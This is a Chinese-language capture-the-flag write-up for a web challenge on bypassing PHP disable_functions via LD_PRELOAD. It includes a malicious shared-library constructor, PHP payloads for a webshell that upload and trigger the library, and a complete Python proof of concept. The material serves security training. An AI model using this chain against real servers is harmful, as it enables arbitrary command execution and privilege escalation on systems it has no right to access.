# Bypass disable_function — LD_PRELOAD

- **原理**：`LD_PRELOAD` 是 Linux 的环境变量，可让新启动的进程优先加载指定的 `.so` 动态库，甚至覆盖系统函数。PHP 禁用了 `system`/`exec` 等命令执行函数，但动态库内的 C 库函数不受 `disable_functions` 限制，借此绕过。
- **条件**：`putenv()`、`error_log()`、`file_put_contents()` 未被禁用；`/tmp` 等目录可写；靶机架构与所用 `.so` 位数匹配（x64）。
- **适用场景**：一句话木马入口，命令执行函数全被禁，但 `putenv` + `error_log` 仍可用，需要绕过 `disable_functions` 启动新进程执行命令。

## 题目信息

- **分类**：Web → Bypass disable_function → LD_PRELOAD
- **首页源码**：`@eval($_REQUEST['ant']);` + `show_source(__FILE__);`，一句话木马，参数名为 `ant`。
- **目标**：读取服务器上 `/flag` 文件内容。

## 环境探测（关键前置）

1. **查看禁用函数**：传 `?ant=phpinfo();`，在 `disable_functions` 中可见 `system`、`exec`、`shell_exec`、`popen`、`proc_open`、`passthru`、`mail` 等均被禁，因此 `ant=system("id")` 无反应。
2. **确认可用函数**：用 `function_exists('xxx')` 逐一探测：`putenv`、`error_log`、`file_put_contents` 可用；`mail`/`exec`/`system` 被禁。
3. **定位 flag**：传 `?ant=print_r(scandir("/"));`，根目录下有两个关键文件：
   - `/flag`：直接 `file_get_contents("/flag")` 返回空，权限 644，`www-data` 读不了；
   - `/readflag`：SUID 程序，执行它才能读出 flag。

结论：必须绕过 `disable_functions` 实现命令执行，且执行的命令是 `/readflag`。

## 漏洞原理

利用链：

1. 自制恶意 `.so`，构造函数读取环境变量 `EVIL_CMDLINE`，把其中的字符串交给 `system()` 执行；
2. 用 `putenv()` 设置 `LD_PRELOAD=恶意so路径` 和 `EVIL_CMDLINE=要执行的命令`；
3. 启动一个新进程：PHP 里 `error_log()` 的邮件模式（mode=1）会 fork 出 `sendmail` 进程，新进程启动时被 `LD_PRELOAD` 注入 `.so`，`system()` 拿到 shell，绕过禁用。

> 坑点：`error_log("x")` 默认 mode=0 只写日志，不会 fork 新进程，`.so` 根本不加载；必须写 `error_log("x", 1, "a@a.com")`。

## 解题步骤

### 1. 准备恶意 so

本地若无 gcc，可直接使用现成编译好的 x64 `.so`（如 `bypass_disablefunc_via_LD_PRELOAD` 仓库中的 `bypass_disablefunc_x64.so`），其构造函数读取 `EVIL_CMDLINE` 环境变量执行：

```c
// 原理示意（so 里的构造函数）
__attribute__((constructor))
void preload() {
    char *cmd = getenv("EVIL_CMDLINE");
    if (cmd) system(cmd);   // system 是 so 里的 C 库函数，不受 PHP 禁用影响
}
```

将 `.so` 做 Base64 编码，方便通过 PHP 上传。

### 2. 上传 so 到靶机

通过 `ant` 参数用 `base64_decode` 还原并写入 `/tmp`：

```php
file_put_contents("/tmp/pwn.so", base64_decode("<so的base64>"));
```

### 3. 设置环境变量并触发

```php
putenv("LD_PRELOAD=/tmp/pwn.so");
putenv("EVIL_CMDLINE=/readflag > /tmp/flagout 2>&1");
error_log("x", 1, "a@a.com");   // mode=1 才会 fork 进程，触发注入
```

### 4. 读取结果

```php
echo file_get_contents("/tmp/flagout");
```

返回内容即 flag。

## 完整 PoC（Python 版）

```python
import urllib.request, urllib.parse, re

B = "http://challenge-xxx.sandbox.ctfhub.com:10800/"
SO_B64 = "<base64编码后的so>"

def ant(code):
    data = urllib.parse.urlencode({"ant": code}).encode()
    req = urllib.request.Request(B, data=data)
    return urllib.request.urlopen(req, timeout=15).read().decode("utf-8", "replace")

# 1. 上传 so
ant('file_put_contents("/tmp/pwn.so", base64_decode("%s"));' % SO_B64)

# 2. 设置环境变量 + 触发
ant('putenv("LD_PRELOAD=/tmp/pwn.so");'
    'putenv("EVIL_CMDLINE=/readflag > /tmp/flagout 2>&1");'
    'error_log("x",1,"a@a.com");')

# 3. 读 flag
r = ant('echo "FLAG=" . file_get_contents("/tmp/flagout") . "=END";')
print(re.search(r"FLAG=(.*?)=END", r, re.S).group(1))
```

## 避坑总结

1. **必须用 `error_log(..., 1, ...)`**：mode=0 不 fork 进程，`LD_PRELOAD` 不生效——这是最容易卡住的地方。
2. **执行 `/readflag` 而不是 `cat /flag`**：flag 文件权限 644，`www-data` 读不了，必须靠 SUID 程序 `/readflag`。
3. **so 位数要匹配**：靶机是 x64，需用 x64 的 `.so`。
4. **so 放到可写目录**：`/tmp` 通常可写。
5. **命令输出重定向到文件**：`system()` 的输出不回显到 HTTP 响应，写文件再读最稳。

- **Flag**：`________`
